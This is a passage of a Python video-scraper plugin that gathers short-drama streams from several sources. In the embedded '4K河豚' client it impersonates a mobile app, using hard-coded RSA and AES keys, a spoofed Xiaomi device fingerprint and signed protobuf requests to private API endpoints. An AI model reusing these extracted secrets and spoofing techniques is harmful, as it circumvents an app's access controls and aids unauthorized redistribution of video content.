        raw = raw[start:]
    end = raw.rfind(">")
    if end > 0:
        raw = raw[:end + 1]
    root = None
    try:
        root = _ET.fromstring(raw)
    except Exception:
        root = None
    if root is not None:
        for video in root.iter("video"):
            name = (video.findtext("name") or "").strip()
            vid = (video.findtext("id") or "").strip()
            lines = []
            for dl in video.findall("dl"):
                for dd in dl.findall("dd"):
                    blob = (dd.text or "").strip()
                    if blob:
                        lines.append((dd.get("flag") or "暴风", blob))
            pf = (video.findtext("vod_play_from") or "").strip()
            pu = (video.findtext("vod_play_url") or "").strip()
            if pf and pu:
                for nm, blob in zip(pf.split("$$$"), pu.split("$$$")):
                    nm, blob = nm.strip(), blob.strip()
                    if nm and blob:
                        lines.append((nm, blob))
            out.append({"id": vid, "name": name, "lines": lines})
        return out
    # ET 解析不了（非法实体/截断）时退回正则粗解，至少把线路捞出来
    for block in re.findall(r"(?is)<video>(.*?)</video>", raw):
        name = (re.search(r"(?is)<name>(.*?)</name>", block) or [None, ""])[1].strip()
        vid = (re.search(r"(?is)<id>(.*?)</id>", block) or [None, ""])[1].strip()
        lines = []
        for flag, blob in re.findall(r'(?is)<dd[^>]*flag="([^"]*)"[^>]*>(.*?)</dd>', block):
            blob = re.sub(r"(?s)<.*?>", "", blob).strip()
            if blob:
                lines.append((flag or "暴风", blob))
        out.append({"id": vid, "name": name, "lines": lines})
    return out


def _mx3_bf_detail(title):
    """暴风线路：剧名对得上就返回 detail 结构，交给 _mx3_split 统一处理。"""
    try:
        items = _bf_items(_bf_fetch(title))
    except Exception:
        return None
    if not items:
        return None
    want = _mx3_core(title)
    pick = None
    for it in items:
        if _mx3_same(want, _mx3_core(it.get("name"))):
            pick = it
            break
    if pick is None or not pick.get("lines"):
        return None
    return {"list": [{"vod_name": pick.get("name"),
                      "vod_play_from": "$$$".join(n for n, _ in pick["lines"]),
                      "vod_play_url": "$$$".join(b for _, b in pick["lines"])}]}


# ---- 短剧狗(duanjugou.top) Z-BlogPHP 站: 站内搜剧名 -> 文章页 -> 夸克分享链接 ----
# 搜索必须带搜索框里的隐藏 key；站方限速「两次搜索间隔 5 秒以上」，过密会回 403/间隔提示页。
# 所以前台详情只用空闲名额查一次；被限速就当没命中，交给后台预热慢慢补。
_DJG_ROOT = "https://duanjugou.top"
_DJG_UA = ("Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 "
           "(KHTML, like Gecko) Chrome/126.0 Safari/537.36")
_DJG_KEY = "1793342537471"           # 搜索表单隐藏字段（站点主题固定值，失效时页面会拒绝）
_DJG_GAP = 6.5                       # 站方要求 5 秒以上，留余量
_DJG_LOCK = threading.Lock()
_DJG_LAST = [0.0]                    # 上一次站内搜索的时间戳
_DJG_EP_RE = re.compile(r"[（(]\s*(\d+)\s*集\s*[)）]")


def _djg_headers():
    return {"User-Agent": _DJG_UA,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "zh-CN,zh;q=0.9",
            "Referer": _DJG_ROOT + "/"}


def _djg_http(url, timeout=12):
    """返回 (HTTP 状态码, 文本)；网络异常返回 (0, "")。"""
    try:
        r = requests.get(url, headers=_djg_headers(), timeout=timeout)
        return int(getattr(r, "status_code", 0) or 0), str(getattr(r, "text", "") or "")
    except Exception:
        return 0, ""


def _djg_clean(s):
    return re.sub(r"\s+", " ", _strip_tags(_unescape(str(s or "")))).strip()


def _djg_search(word, wait=False):
    """站内搜剧名，返回 [(文章id, 剧名)]；被限速/被拒/网络失败返回 None。"""
    word = re.sub(r"\s+", " ", str(word or "")).strip()
    if not word:
        return None
    if not _DJG_LOCK.acquire(timeout=12 if wait else 0.3):
        return None
    try:
        gap = _DJG_GAP - (time.time() - _DJG_LAST[0])
        if gap > 0:
            if not wait or gap > 14:
                return None          # 前台不等：留给后台预热
            time.sleep(gap)
        url = "%s/search.php?q=%s&key=%s" % (_DJG_ROOT, quote(word, safe=""), _DJG_KEY)
        st, h = _djg_http(url)
        _DJG_LAST[0] = time.time()
        # 注意：正常页面底部公告里也有「搜索间隔」字样，不能拿它判限流；
        # 真被拒是 403 页「访问被拒绝 / 过于频繁 / 建议等待 N 秒后重试」
        if st == 403 or "访问被拒绝" in h or "过于频繁" in h or "建议等待" in h:
            _DJG_LAST[0] = time.time() + 10      # 被拒后多晾 10 秒，别接着撞墙
            return None
        if st != 200 or not h:
            return None
        out, seen = [], set()
        for blk in re.findall(r'(?is)<article[^>]*class="[^"]*post-item-row[^"]*"[^>]*>(.*?)</article>', h):
            am = (re.search(r'(?is)<h2[^>]*class="[^"]*post-title[^"]*"[^>]*>\s*<a[^>]+href="([^"]+)"[^>]*title="([^"]*)"', blk)
                  or re.search(r'(?is)<h2[^>]*class="[^"]*post-title[^"]*"[^>]*>\s*<a[^>]+href="([^"]+)"[^>]*>(.*?)</a>', blk))
            if not am:
                continue
            href, nm = am.group(1), _djg_clean(am.group(2))
            im = re.search(r"/(\d+)\.html", href)
            if not im or not nm or im.group(1) in seen:
                continue
            seen.add(im.group(1))
            out.append((im.group(1), nm))
        return out
    finally:
        _DJG_LOCK.release()


def _djg_article(aid):
    """抓文章页：返回 (标题, [夸克分享链接])。"""
    st, h = _djg_http("%s/%s.html" % (_DJG_ROOT, aid))
    if st != 200 or not h:
        return "", []
    tm = re.search(r'(?is)<h1[^>]*class="[^"]*post-title[^"]*"[^>]*>(.*?)</h1>', h)
    title = _djg_clean(tm.group(1)) if tm else ""
    cm = re.search(r'(?is)<div[^>]*class="[^"]*post-content[^"]*"[^>]*>(.*?)</div>', h)
    seg = cm.group(1) if cm else h
    links = []
    for u in re.findall(r"https?://pan\.quark\.cn/s/[A-Za-z0-9_-]+", seg):
        if u not in links:
            links.append(u)
    return title, links


def _djg_episodes(name):
    m = _DJG_EP_RE.search(str(name or ""))
    return int(m.group(1)) if m else 0


def _djg_queries(title):
    """红果剧名 -> 短剧狗能搜到的关键词：站内是整串子串匹配，标点要保留，只去掉（N集）括号。"""
    raw = str(title or "").strip()
    qs = []

    def add(q):
        q = re.sub(r"\s+", " ", q).strip().strip("《》「」")
        if len(q) >= 2 and q not in qs:
            qs.append(q)

    base = _DJG_EP_RE.sub("", raw)
    add(base)
    # 其次：按标点切出较长的一段（站方公告也建议用简短词汇搜）
    segs = [x.strip() for x in re.split(r"[，,：:、。！!？?·—\-\s]+", base) if x.strip()]
    segs.sort(key=len, reverse=True)
    for s in segs[:2]:
        add(s)
    add(_mx3_core(raw))
    return qs[:3]


def _djg_season(name):
    return _hg_season_no(_DJG_EP_RE.sub("", str(name or "")))


def _djg_same_title(want, cand):
    """剧名对得上，且季数一致（缺季标记按 0 算，不把不同季硬配到一起）。"""
    if not _mx3_same(_mx3_core(want), _mx3_core(cand)):
        return False
    return _djg_season(want) == _djg_season(cand)


def _mx3_djg_detail(title, cap=0, bg=False):
    """短剧狗线路：站内搜剧名 -> 同名文章取夸克分享链接 -> 木偶夸克驱动列集，交 _mx3_split 处理。"""
    try:
        items = None
        for i, qw in enumerate(_djg_queries(title)):
            if i and not bg:
                break            # 前台只查一次，站内限速 5 秒以上
            items = _djg_search(qw, wait=bool(bg))
            if items is None:
                return None      # 被限速/被拒：这次查不了，不算「没有」
            if items:
                break
        if not items:
            return None
        cands, seen_ep = [], set()
        for aid, nm in items:
            if not _djg_same_title(title, nm):
                continue
            eps = _djg_episodes(nm)
            if eps and (eps < 3 or eps > 800):
                continue         # 同规则：少于 3 集多半错配，超 800 集不挂
            if eps and eps in seen_ep:
                continue         # 同集数的重发稿只留最新那篇
            if eps:
                seen_ep.add(eps)
            cands.append((aid, nm, eps))
        if not cands:
            return None
        # 集数多者优先 -> 新文章(id 大)优先；红果总集数在候选里有同集数版本时，
        # 保证它占前 2 的一个名额（编号顺序与 _pick 的「集数多者在前」保持一致）。
        cands.sort(key=lambda c: (c[2], int(c[0])), reverse=True)
        pick = []
        if cap:
            for c in cands:
                if c[2] == cap:
                    pick.append(c)
                    break
        for c in cands:
            if len(pick) >= 2:
                break
            if c not in pick:
                pick.append(c)
        pick.sort(key=lambda c: (c[2], int(c[0])), reverse=True)
        links, site_name = [], ""
        for aid, nm, _eps in pick:
            at, ql = _djg_article(aid)
            site_name = site_name or at or nm
            for u in ql:
                if u not in links:
                    links.append(u)
        if not links:
            return None
        data = _detail_from_links_parallel(links[:2], "quark", max_workers=2)
        if not data or not data.get("vod_play_from"):
            return None
        return {"list": [{"vod_name": site_name or title,
                          "vod_play_from": data.get("vod_play_from"),
                          "vod_play_url": data.get("vod_play_url")}]}
    except Exception:
        return None


def _mx3_play(flag, vid):
    """久久 / 新短剧 / 4K河豚 / 短剧狗 的 token 交给各自解析。"""
    f = str(flag or "")
    try:
        if f.startswith(_MX3_JJ):
            return play(f, vid, None)
        if f.startswith(_MX3_DJG):
            # 短剧狗给的是夸克分享信息，与久久同格式，走同一套夸克解析
            return play(f, vid, None)
        if f.startswith(_MX3_XD):
            return xd_play(f, vid, None)
        if f.startswith(_MX3_4K):
            c = _mx3_4k_client()
            if c is not None:
                return c.playerContent(f, vid, None)
    except Exception as e:
        return {"parse": 0, "jx": 0, "url": "", "msg": "备用线路解析失败：" + str(e)[:80]}
    return None


def _mx3_init(ext):
    """两个网盘源各自的 CK / 分片配置初始化（读 网盘ck.json，缺 CK 也能跑游客线）。"""
    for fn in ("_init_pan_cookies", "xd_init_pan_cookies"):
        try:
            obj = globals().get(fn)
            if obj:
                obj(ext if isinstance(ext, dict) else {})
        except Exception:
            pass
    for fn in ("mt_config", "xd_mt_config"):
        try:
            obj = globals().get(fn)
            if obj:
                obj(thread=(ext or {}).get("mt_thread"),
                    chunk=(ext or {}).get("mt_chunk"))
        except Exception:
            pass


# ==================== 内嵌: 4K河豚 ====================
# -*- coding: utf-8 -*-
import base64
import json
import random
import re
import struct
import time
import uuid

try:
    import requests
except Exception:
    requests = None

try:
    from Crypto.Cipher import AES, PKCS1_v1_5
    from Crypto.PublicKey import RSA
    from Crypto.Util.Padding import pad, unpad
except Exception:
    AES = PKCS1_v1_5 = RSA = None

try:
    from base.spider import Spider as BaseSpider
except Exception:
    class BaseSpider(object):
        pass

class _HT4KS(BaseSpider):
    CONFIG = {
        "appName": "河豚",
        "publicKey": "MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCr8SzZhjYy+rsya1K09t8d2K50pWFoBkgUqMpKOiW+3IEVKd4eTdvg9RSOjQ82kypL6R9BnsmrS1V8s4PVDwjQbUtYhTPPC9Hz16qY7rpD6m0d2vr09/UpWQ5uOy9PR0QTrsioveZ+DIe9jc3C+zBCu/kZSY/R8stwJoiitki3gwIDAQAB",
        "mSafeCode": "V04XQZNYRWN6T0JODZFIAG5CTZB3PT0=",
        "dataIv": "OC1A06E197EF10CF3F6058CA7A803B5E",
        "pkg": "com.djlxxl.xcydzkj",
        "host": "https://az1-1456692500.cos.ap-guangzhou.myqcloud.com/az1.txt",
        "vName": "7.0.0.2",
        "from": "蓝光4k,蓝光"
    }

    def getName(self):
        return self.cfg.get("appName", "河豚")

    def init(self, extend=""):
        self.cfg = dict(self.CONFIG)
        if isinstance(extend, str) and '$' in extend:
            path, key = extend.split('$', 1)
            ext = self._load_config(path.strip(), key.strip())
            if isinstance(ext, dict):
                self.cfg.update(ext)
            elif ext:
                self.cfg['host'] = str(ext).strip()
        elif isinstance(extend, dict):
            self.cfg.update(extend)
        elif isinstance(extend, str) and extend.strip():
            try:
                self.cfg.update(json.loads(extend)) if extend.startswith('{') else setattr(self, 'host', extend.strip())
            except:
                self.cfg['host'] = extend.strip()

        self.host = str(self.cfg.get("host", "")).rstrip("/")
        self.public_key = str(self.cfg.get("publicKey", ""))
        self.data_key = str(self.cfg.get("mSafeCode", ""))
        self.data_iv = str(self.cfg.get("dataIv", ""))
        self.common_key = "ed5fdsgucxumegqa"
        self.version = str(self.cfg.get("vName", "3.0.2.1"))
        self.session = requests.Session() if requests else None
        self.dynamic_key = ""

        from_config = self.cfg.get("from", "")
        self.line_order, self.line_block = [], []
        if from_config and '@' in from_config:
            parts = from_config.split('@')
            if parts[0].strip():
                self.line_order = [k.strip() for k in re.split(r',|@@', parts[0]) if k.strip()]
            if len(parts) > 1 and parts[1].strip():
                self.line_block = [k.strip() for k in re.split(r',|@@', parts[1]) if k.strip()]
        elif from_config:
            self.line_order = [k.strip() for k in re.split(r',|@@', from_config) if k.strip()]

        if self.host and self.session and self.host.endswith(('.txt', '.json')):
            try:
                domain = self.session.get(self.host, timeout=12).json().get("domain", "").strip().rstrip("/")
                if domain:
                    self.host = domain
            except:
                pass

        if self.host:
            try:
                self._load_dynamic_key()
            except:
                pass

    def _load_config(self, config_path, config_key=None):
        try:
            fetcher = self.fetch if hasattr(self, 'fetch') else lambda url, **kw: requests.get(url, timeout=12)
            content = fetcher(config_path, headers={}).text
            try:
                config = json.loads(content)
            except:
                content = re.sub(r'(export\s+default\s+|module\.exports\s*=)|//.*?$|/\*.*?\*/', '', content, flags=re.MULTILINE|re.DOTALL)
                config = json.loads(re.search(r'(\{[\s\S]*\})', content).group(1))
            return config.get(config_key) if config_key else config
        except:
            return None

    def isVideoFormat(self, url):
        return bool(re.search(r"(?i)\.(?:mp4|m3u8|flv|mkv|avi|ts|mov|mpd|m4a|wmv)(?:\?.*)?$", str(url)))

    def manualVideoCheck(self):
        return False

    @staticmethod
    def _varint(value):
        value = int(value)
        out = bytearray()
        while value > 0x7f:
            out.append((value & 0x7f) | 0x80)
            value >>= 7
        out.append(value)
        return bytes(out)

    @classmethod
    def _pb_int(cls, field, value):
        return cls._varint(field << 3) + cls._varint(value)

    @classmethod
    def _pb_bytes(cls, field, value):
        if isinstance(value, str):
            value = value.encode("utf-8")
        return cls._varint((field << 3) | 2) + cls._varint(len(value)) + value

    @staticmethod
    def _read_varint(data, pos):
        value = 0
        shift = 0
        while pos < len(data):
            b = data[pos]
            pos += 1
            value |= (b & 0x7f) << shift
            if not b & 0x80:
                return value, pos
            shift += 7
        raise ValueError("bad protobuf varint")

    @classmethod
    def _pb_parse(cls, data):
        fields = {}
        pos = 0
        while pos < len(data):
            key, pos = cls._read_varint(data, pos)
            field, wire = key >> 3, key & 7
            if wire == 0:
                value, pos = cls._read_varint(data, pos)
            elif wire == 1:
                value = data[pos:pos + 8]
                pos += 8
            elif wire == 2:
                size, pos = cls._read_varint(data, pos)
                value = data[pos:pos + size]
                pos += size
            elif wire == 5:
                value = data[pos:pos + 4]
                pos += 4
            else:
                raise ValueError("unsupported protobuf wire type: %s" % wire)
            fields.setdefault(field, []).append(value)
        return fields

    @staticmethod
    def _first(fields, number, default=b""):
        values = fields.get(number)
        return values[0] if values else default

    @staticmethod
    def _text(value):
        if isinstance(value, bytes):
            return value.decode("utf-8", "ignore")
        return str(value or "")

    @staticmethod
    def _random(length):
        chars = "1234567890ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
        return "".join(random.choice(chars) for _ in range(max(0, length - 1))) + "="

    @staticmethod
    def _check_crypto():
        if AES is None or RSA is None:
            raise RuntimeError("缺少 pycryptodome")

    @classmethod
    def _aes_encrypt_ecb(cls, text, key):
        cls._check_crypto()
        cipher = AES.new(key.encode("utf-8"), AES.MODE_ECB)
        return base64.b64encode(cipher.encrypt(pad(text.encode("utf-8"), AES.block_size))).decode("utf-8")

    @classmethod
    def _aes_decrypt_ecb(cls, text, key):
        cls._check_crypto()
        raw = base64.b64decode(text)
        cipher = AES.new(key.encode("utf-8"), AES.MODE_ECB)
        return unpad(cipher.decrypt(raw), AES.block_size).decode("utf-8", "ignore")

    @classmethod
    def _aes_encrypt_cbc_hex(cls, text, key):
        cls._check_crypto()
        key_b = key.encode("utf-8")
        cipher = AES.new(key_b, AES.MODE_CBC, iv=key_b)
        return cipher.encrypt(pad(text.encode("utf-8"), AES.block_size)).hex()

    @classmethod
    def _rsa_encrypt(cls, text, public_key_b64):
        cls._check_crypto()
        der = base64.b64decode(public_key_b64)
        key = RSA.import_key(der)
        return base64.b64encode(PKCS1_v1_5.new(key).encrypt(text.encode("utf-8"))).decode("utf-8")

    def _device(self):
        uid = uuid.uuid4().hex.upper()
        return {
            "country": "CN", "vName": self.version, "cpuId": "MT6893Z%2FCZA", "young": 0,
            "facturer": "Xiaomi", "pkg": self.cfg.get("pkg", ""), "uuid": uid,
            "resolution": "1080x2272", "mac": "02%3A00%3A00%3A00%3A00%3A00", "abid": "397",
            "model": "M2012K11AC", "plat": "android", "udid": uid, "dpi": "440", "net": "1",
            "lang": "zh", "brand": "Xiaomi", "density": "2.75", "appName": self.cfg.get("appName", "橘汁"),
            "cpu": "arm64-v8a", "chid": "10000", "carrier": "%E8%81%94%E9%80%9A",
            "_vOsCode": 30, "vOs": "11", "v": 1, "tenantId": "",
            "vApp": self.version.replace(".", ""), "device": 0, "androidID": uid.lower()[:16]
        }

    def _public_headers(self, protobuf=True):
        key = self.dynamic_key or self.public_key
        device = self._device()
        timestamp = int(time.time() * 1000)
        random_str = self._random(16)
        vapp = device.get("vApp") or "3019"
        device["sig"] = self._rsa_encrypt(str(timestamp) + random_str + vapp, key)
        device["random_str"] = random_str
        device["timestamp"] = timestamp
        sig23 = self._aes_encrypt_ecb(str(timestamp) + random_str, self.data_iv)
        device["sig2"] = sig23[:8]
        device["sig3"] = sig23[8:]
        params = self._aes_encrypt_cbc_hex(json.dumps(device, ensure_ascii=False, separators=(",", ":")), self.common_key)
        ctype = "application/x-protobuf" if protobuf else "application/json; charset=utf-8"
        accept = "application/x-protobuf" if protobuf else "application/json"
        return {
            "User-Agent": "okhttp/3.12.1", "Accept": accept, "Content-Type": ctype,
            "publicParams": json.dumps({"paramsData": params}, ensure_ascii=False, separators=(",", ":"))
        }

    def _secure_body(self, params):
        timestamp = int(time.time() * 1000)
        random8 = self._random(8)
        fake20 = self._random(20)
        query = "&".join("%s=%s" % (k, v) for k, v in params.items() if v is not None and str(v) != "")
        encrypted = random8 + self._aes_encrypt_ecb(query + str(timestamp), self.data_key)
        return b"".join([
            self._pb_bytes(1, encrypted[:20]), self._pb_bytes(2, encrypted[20:]),
            self._pb_bytes(3, fake20), self._pb_int(4, timestamp), self._pb_bytes(5, random8)
        ])

    def _post(self, path, body):
        if not self.session or not self.host:
            raise RuntimeError("接口域名获取失败")
        r = self.session.post(self.host + path, data=body, headers=self._public_headers(True), timeout=18)
        r.raise_for_status()
        return r.content

    def _get_json(self, path):
        if not self.session or not self.host:
            raise RuntimeError("接口域名获取失败")
        r = self.session.get(self.host + path, headers=self._public_headers(False), timeout=18)
        r.raise_for_status()
        return r.json()

    def _api_data(self, raw):
        return self._first(self._pb_parse(raw), 3, b"")

    def _load_dynamic_key(self):
        timestamp = int(time.time() * 1000)
        random_str = self._random(16)
        sign = self._rsa_encrypt(str(timestamp) + random_str, self.public_key)
        body = b"".join([
            self._pb_int(1, timestamp), self._pb_bytes(2, sign), self._pb_bytes(3, self._random(16)),
            self._pb_bytes(4, random_str), self._pb_bytes(5, self._random(16))
        ])
        data = self._api_data(self._post("/api/v5/find/app/zone", body))
        f = self._pb_parse(data)
        self.dynamic_key = "".join(self._text(self._first(f, n)) for n in (2, 3, 4, 5))

    def _parse_cover(self, raw):
        f = self._pb_parse(raw)
        return {"path": self._text(self._first(f, 1)), "thumb": self._text(self._first(f, 2))}

    def _parse_drama(self, raw):
        f = self._pb_parse(raw)
        cover = self._parse_cover(self._first(f, 2, b"")) if self._first(f, 2, b"") else {}
        return {
            "vod_id": str(self._first(f, 3, 0)), "vod_name": self._text(self._first(f, 5)),
            "vod_pic": cover.get("thumb") or cover.get("path", ""), "vod_remarks": self._text(self._first(f, 13)),
            "vod_year": str(self._first(f, 14, "")), "vod_area": self._text(self._first(f, 1))
        }

    def _parse_drama_page(self, raw):
        page = self._pb_parse(self._api_data(raw))
        return [self._parse_drama(v) for v in page.get(1, [])]

    def _parse_video(self, raw):
        f = self._pb_parse(raw)
        return {
            "title": self._text(self._first(f, 2)), "path": self._text(self._first(f, 4)),
            "source": self._text(self._first(f, 9)), "source_cn": self._text(self._first(f, 10))
        }

    def _is_match_line(self, line_name, keyword):
        name = line_name.strip().lower()
        key = keyword.strip()
        try:
            if key.startswith('/') and key.endswith('/'):
                return bool(re.search(key[1:-1], name, re.IGNORECASE))
        except:
            pass
        return key.lower() in name

    def _sort_and_filter_lines(self, lines):
        if not lines:
            return lines
        if self.line_block:
            filtered = [l for l in lines if not any(self._is_match_line(l['name'], kw) for kw in self.line_block)]
            lines = filtered
        if self.line_order:
            sorted_lines = []
            remaining = lines[:]
            for keyword in self.line_order:
                matched, unmatched = [], []
                for line in remaining:
                    (matched if self._is_match_line(line['name'], keyword) else unmatched).append(line)
                sorted_lines.extend(matched)
                remaining = unmatched
            lines = sorted_lines + remaining
        return lines

    def homeContent(self, filter):
        try:
            obj = self._get_json("/api/v3/drama/getCategory?orderBy=type_id")
            classes = []
            for item in obj.get("data") or []:
                if str(item.get("name", "")) == "公告":
                    continue
                tid, name = str(item.get("id", "")), str(item.get("name", ""))
                if not tid:
                    continue
                classes.append({"type_id": tid, "type_name": name})
            return {"class": classes}
        except:
            return {"class": []}

    def homeVideoContent(self):
        try:
            obj = self._get_json("/api/ex/v3/security/tag/list")
            data = obj.get("data", "")
            if data and isinstance(data, str):
                stripped = data.strip()
                if stripped and stripped[0] not in ('[', '{'):
                    data = self._aes_decrypt_ecb(data, self.data_key)
                    data = self._aes_decrypt_ecb(data, self.data_iv)
            arr = json.loads(data) if isinstance(data, str) else data
            videos = []
            for block in arr or []:
                for section in block.get("sections") or []:
                    for vod in section.get("vodList") or []:
                        pic = (vod.get("coverImage") or {}).get("path", "")
                        videos.append({"vod_id": str(vod.get("id", "")), "vod_name": vod.get("name", ""), "vod_pic": pic, "vod_remarks": vod.get("remark", "")})
            return {"list": videos}
        except:
            return {"list": []}

    def categoryContent(self, tid, pg, filter, extend):
        params = {
            "pagesize": "21", 
            "typeId1": str(tid), 
            "page": str(pg),
            "vodOrderBy": (extend or {}).get("排序", "最新"),
            "vodArea": (extend or {}).get("地区", ""), 
            "vodLang": (extend or {}).get("语言", ""),
            "vodClass": (extend or {}).get("类型", ""), 
            "vodYear": (extend or {}).get("年份", "")
        }
        try:
            raw = self._post("/api/proto/v5/drama/category", self._secure_body(params))
            f = self._pb_parse(self._api_data(raw))
            dramas = []
            for item in f.get(1, []):
                if not isinstance(item, bytes):
                    continue
                df = self._pb_parse(item)
                pic = ""
                cover_raw = self._first(df, 2, b"")
                if cover_raw:
                    cf = self._pb_parse(cover_raw)
                    for vals in cf.values():
                        for v in vals:
                            t = self._text(v)
                            t = re.sub(r'^[^h]*', '', t)
                            if t.startswith('http'):
                                pic = t
                                break
                        if pic:
                            break
                dramas.append({
                    "vod_id": str(self._first(df, 3, 0)),
                    "vod_name": self._text(self._first(df, 5)),
                    "vod_pic": pic,
                    "vod_remarks": self._text(self._first(df, 13))
                })
            return {"list": dramas, "page": int(pg), "pagecount": 9999, "limit": 21, "total": 9999}
        except:
            return {"list": [], "page": int(pg or 1), "pagecount": 0, "limit": 21, "total": 0}

    def detailContent(self, ids):
        try:
            raw = self._post("/api/proto/v5/drama/getDetail", self._secure_body({"id": str(ids[0])}))
            f = self._pb_parse(self._api_data(raw))
            cover_raw = self._first(f, 2, b"")
            cover = self._parse_cover(cover_raw) if cover_raw else {}
            sources = {}
            for item in f.get(29, []):
                video = self._parse_video(item)
                quality = video.get("source_cn", "") or video.get("source", "") or "未知"
                source = video.get("source", "") or ""
                line_name = f"{quality} ({source})" if source and quality != source else quality
                path = video["path"]
                if not self.isVideoFormat(path):
                    token = base64.b64encode(json.dumps({"vodPlayFrom": video["source"], "playUrl": path}, ensure_ascii=False, separators=(",", ":")).encode()).decode()
                else:
                    token = path
                sources.setdefault(line_name, []).append((video["title"] or "播放") + "$" + token)
            
            lines = [{"name": name, "urls": urls} for name, urls in sources.items()]
            lines = self._sort_and_filter_lines(lines)
            play_from = "$$$".join([line["name"] for line in lines])
            play_url = "$$$".join(["#".join(line["urls"]) for line in lines])
            
            vod = {
                "vod_id": str(ids[0]), "vod_name": self._text(self._first(f, 9)),
                "vod_pic": cover.get("path") or cover.get("thumb", ""),
                "vod_actor": self._text(self._first(f, 25)), "vod_director": self._text(self._first(f, 12)),
                "vod_area": self._text(self._first(f, 1)), "vod_year": str(self._first(f, 18, "")),
                "vod_remarks": self._text(self._first(f, 26)), "vod_content": self._text(self._first(f, 6)),
                "vod_play_from": play_from, "vod_play_url": play_url
            }
            return {"list": [vod]}
        except:
            return {"list": []}

    def searchContent(self, key, quick, pg="1"):
        try:
            raw = self._post("/api/proto/v5/drama/search", self._secure_body({"searchKeys": key, "page": str(pg), "pagesize": "21"}))
            results = self._parse_drama_page(raw)
            # 只取第一个搜索结果，确保精准匹配
            if results:
                return {"list": [results[0]]}
            return {"list": []}
        except:
            return {"list": []}

    def playerContent(self, flag, id, vipFlags):
        try:
            if self.isVideoFormat(id):
                return {"parse": 0, "url": id, "header": {}}
            params = json.loads(base64.b64decode(id).decode("utf-8"))
            raw = self._post("/api/proto/v5/videoUsableUrl", self._secure_body(params))
            f = self._pb_parse(self._api_data(raw))
            headers = {}
            for entry in f.get(6, []):
                ef = self._pb_parse(entry)
                k, v = self._text(self._first(ef, 1)), self._text(self._first(ef, 2))
                if k:
                    headers[k] = v
            return {"parse": 0, "url": self._text(self._first(f, 1)), "header": headers}
        except:
            return {"parse": 1, "url": id, "header": {}}

    def localProxy(self, param):
        return [404, "text/plain", "", None]

    def destroy(self):
        if self.session:
            try:
                self.session.close()
            except:
                pass